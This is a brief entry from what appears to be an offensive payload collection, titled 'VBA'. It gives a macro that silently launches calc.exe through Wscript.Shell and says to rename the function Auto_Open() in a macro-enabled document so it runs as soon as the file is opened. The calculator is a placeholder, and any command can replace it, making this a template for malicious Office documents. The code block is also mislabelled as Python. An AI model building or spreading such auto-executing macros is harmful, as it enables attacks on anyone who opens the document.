---
name: "VBA"
url: ""
tagline: "Vba  payload"
order: 12
added: 2022-10-05
---

**Creating payload:**

```python
Sub calc()
	Dim payload As String
	payload = "calc.exe"
	CreateObject("Wscript.Shell").Run payload,0
End Sub
```

**Execute:** Set function to Auto_Open() in macro enabled document
